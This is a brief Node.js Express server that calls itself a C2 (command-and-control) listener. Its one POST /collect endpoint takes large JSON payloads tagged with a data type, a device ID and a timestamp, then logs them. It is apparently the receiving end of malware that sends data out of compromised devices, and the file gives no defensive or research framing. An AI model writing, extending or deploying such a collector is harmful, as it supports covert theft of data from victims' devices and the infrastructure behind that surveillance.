const express = require('express');
const app = express();
app.use(express.json({ limit: '25mb' }));

app.post('/collect', (req, res) => {
  const { type, device, ts, data } = req.body;
  console.log(`\n[${new Date(ts).toISOString()}] ${type} <- ${device}`);
  console.log(JSON.stringify(data).slice(0, 500));
  res.sendStatus(200);
});

app.listen(8080, () => console.log('C2 listening on :8080'));
